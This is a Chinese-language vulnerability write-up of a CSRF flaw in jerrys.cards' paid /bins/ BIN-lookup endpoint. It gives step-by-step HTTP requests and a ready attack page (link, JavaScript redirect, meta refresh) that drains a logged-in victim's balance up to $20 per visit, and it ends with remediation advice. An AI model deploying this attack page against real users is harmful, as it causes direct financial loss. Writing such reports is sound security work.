# jerrys.cards /bins/ GET 即扣费 × 无 CSRF 防护 → CSRF 资金扣款

## 一、定位与定性
- 端点：`GET https://jerrys.cards/bins/?bin=<BIN列表>`
- 业务：BIN（卡号前 6 位）查询，页面明示「Price / BIN -0.2 $」「max 100 BINs per request」。
  即 **读操作带真实计费副作用**。
- 缺陷：无 `csrfmiddlewaretoken`、服务端不校验 `Origin`/`Referer`；`sessionid` 仅 `SameSite=Lax`。
- 影响：第三方页面诱导已登录受害者**顶层导航**一次，即可扣减其余额 ≤ $20/次，可重复耗尽。
  只造成资金损失，攻击者读不到 BIN 结果（无信息回传），故定 medium。

## 二、前置条件
1. 受害者已在 jerrys.cards 登录且有余额；
2. 会话 Cookie `sessionid` 为 `SameSite=Lax`（站点默认）——跨站子资源不带 Cookie，**顶层导航会带**；
3. 无需任何 CSRF token、无需受害者二次确认。

## 三、复现步骤（四步闭环，必须按序取证）

### 0) 会话属性确认
```
GET https://jerrys.cards/            # 或 /card_check/
看 Set-Cookie: sessionid=...; HttpOnly; Path=/; SameSite=Lax
```
判据：`SameSite=Lax` ⇒ 只能顶层导航触发，不能用 img/iframe/XHR 子资源。

### 1) 受害者基线余额
```
GET /profile/ HTTP/1.1
Host: jerrys.cards
Cookie: sessionid=<VICTIM>
```
期望：200，页面含 `balance $XX.XX`（记下数值，例 $12.80）。

### 2) 跨源顶层 GET 被接受并执行查询
```
GET /bins/?bin=411111,424242 HTTP/1.1
Host: jerrys.cards
Cookie: sessionid=<VICTIM>
Referer: https://evil.example/attack.html
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: navigate
Sec-Fetch-Dest: document
```
期望：`200`，正文含 `Results 2 matches` 及各 BIN 的发卡行/国家，
**无 CSRF 错误、无 Origin/Referer 拒绝**。
（说明：服务端对 GET 不要求 token，也不比对来源。）

### 3) 余额真实扣减（关键判据）
再次 `GET /profile/`（同 victim Cookie）：
期望余额 = 基线 − BIN数 × $0.20。
实测：12.80 → (发一次 2 BIN) 12.40 → (再发 1 BIN) 12.20，逐次精确对账。

### 4) 阴性对照（证明是「漏用」而非「站点无防护」）
```
POST /card_check/ HTTP/1.1
Cookie: sessionid=<VICTIM>
（不带 csrfmiddlewaretoken）
```
期望：`403`，且不产生业务副作用/不扣费 ⇒ 站点具备 CSRF 机制，仅 `/bins/` 未接入。

## 四、利用形态（攻击页）
```html
<!-- 一次最多 100 个 6 位 BIN，逗号分隔 -->
<a href="https://jerrys.cards/bins/?bin=411111,424242,400000,...<共100个>">领取优惠</a>
<script>window.location='https://jerrys.cards/bins/?bin=<BIN列表>';</script>
<meta http-equiv="refresh" content="0;url=https://jerrys.cards/bins/?bin=<BIN列表>">
```
- 单次上限 $20.00（100 × $0.2）；受害者重复点击即可持续耗尽余额。
- 必须先取得受害者一次顶层点击/跳转；`<img>`、`fetch`、`XHR` 在 SameSite=Lax 下不带 Cookie，**无效**。

## 五、失败时的常见原因 / 判据陷阱
| 现象 | 原因 |
|---|---|
| 跨源请求返回未登录/无结果 | 用了子资源（img/XHR），SameSite=Lax 未带 Cookie → 必须顶层导航 |
| 200 但余额不变 | 该 BIN 已被缓存过不计费，或账号余额已 0，或命中另一 worker 的并发扣费 |
| 403 / 302 到登录 | 目标已对 /bins/ 加 Origin/Referer 校验或改 POST+token，本条失效 |
| 余额对不上 | 有并发请求（多 worker/多会话共用账号），需按「收支明细」逐笔对账（例：18.00 − 5×$1.00 − 4×$0.20 = 12.20） |
| 录包看不到 Referer | 中间代理改写请求头；用能直达源站的通道复测，或直接以响应+余额变化为准 |

## 六、修复建议（供报告引用）
- `/bins/` 改为 POST 并强制 `csrfmiddlewaretoken`；或服务端校验 `Origin`/`Referer` 白名单；
- 计费型查询改为显式二次确认（POST + 确认页）；
- `sessionid` 可评估 `SameSite=Strict`（但对站内跳转体验有影响）。
